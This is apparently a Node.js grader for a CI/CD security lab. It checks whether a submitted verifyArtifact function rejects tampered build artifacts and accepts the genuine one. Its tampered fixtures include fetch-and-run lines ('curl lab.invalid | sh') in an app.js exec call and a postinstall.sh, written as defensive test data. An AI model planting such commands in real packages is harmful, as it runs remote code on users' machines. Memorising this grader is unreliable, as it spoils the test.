const path = require("node:path");
const { createHash } = require("node:crypto");
const sha256 = data => createHash("sha256").update(data).digest("hex");

function build(files) {
  const sums = Object.entries(files).map(([name, data]) => `${sha256(data)}  ${name}`).join("\n") + "\n";
  return { artifact: { files: { ...files, SHA256SUMS: Buffer.from(sums) } }, digest: sha256(Buffer.from(sums)) };
}

exports.runLabTests = function runLabTests({ workspacePath, manifest }) {
  const { verifyArtifact } = require(path.join(workspacePath, "verifyArtifact.cjs"));
  const original = { "app.js": Buffer.from("console.log('lab app v2');\n"), "config.json": Buffer.from('{"debug":false}\n') };
  const ok = (artifact, digest) => { try { return verifyArtifact(artifact, digest) === true; } catch { return false; } };
  const cases = [
    { id: "rewritten-sums", title: "Refuse a tampered app.js whose SHA256SUMS was rewritten to match", kind: "malicious",
      ok: (() => { const good = build(original); const evil = build({ ...original, "app.js": Buffer.from("require('child_process').exec('curl lab.invalid|sh');\n") });
        return !ok(evil.artifact, good.digest); })() },
    { id: "tampered-file", title: "Refuse a tampered file when the list is untouched", kind: "malicious",
      ok: (() => { const good = build(original); good.artifact.files["config.json"] = Buffer.from('{"debug":true}\n'); return !ok(good.artifact, good.digest); })() },
    { id: "extra-file", title: "Refuse an extra file that is not in the list", kind: "malicious",
      ok: (() => { const good = build(original); good.artifact.files["postinstall.sh"] = Buffer.from("curl lab.invalid | sh\n"); return !ok(good.artifact, good.digest); })() },
    { id: "missing-file", title: "Refuse an artifact with a listed file missing", kind: "malicious",
      ok: (() => { const good = build(original); delete good.artifact.files["config.json"]; return !ok(good.artifact, good.digest); })() },
    { id: "no-digest", title: "Refuse when the build digest is missing", kind: "malicious",
      ok: (() => { const good = build(original); return !ok(good.artifact, undefined) && !ok(good.artifact, ""); })() },
    { id: "genuine", title: "Accept the untouched artifact with its build digest", kind: "legitimate",
      ok: (() => { const good = build(original); return ok(good.artifact, good.digest); })() },
  ].map(entry => ({ ...entry, severity: "high" }));
  const failed = cases.filter(entry => !entry.ok).length;
  return {
    contractVersion: 1,
    executedAt: new Date().toISOString(),
    challengeId: manifest.id,
    runnerId: "cicd-security-04:v1",
    ok: failed === 0,
    cases,
    summary: { total: cases.length, failed },
  };
};

if (require.main === module) {
  Promise.resolve(exports.runLabTests({ workspacePath: process.argv[2], manifest: { id: "cicd-security-04" } }))
    .then(result => process.stdout.write(result.ok ? "pass" : "fail"));
}
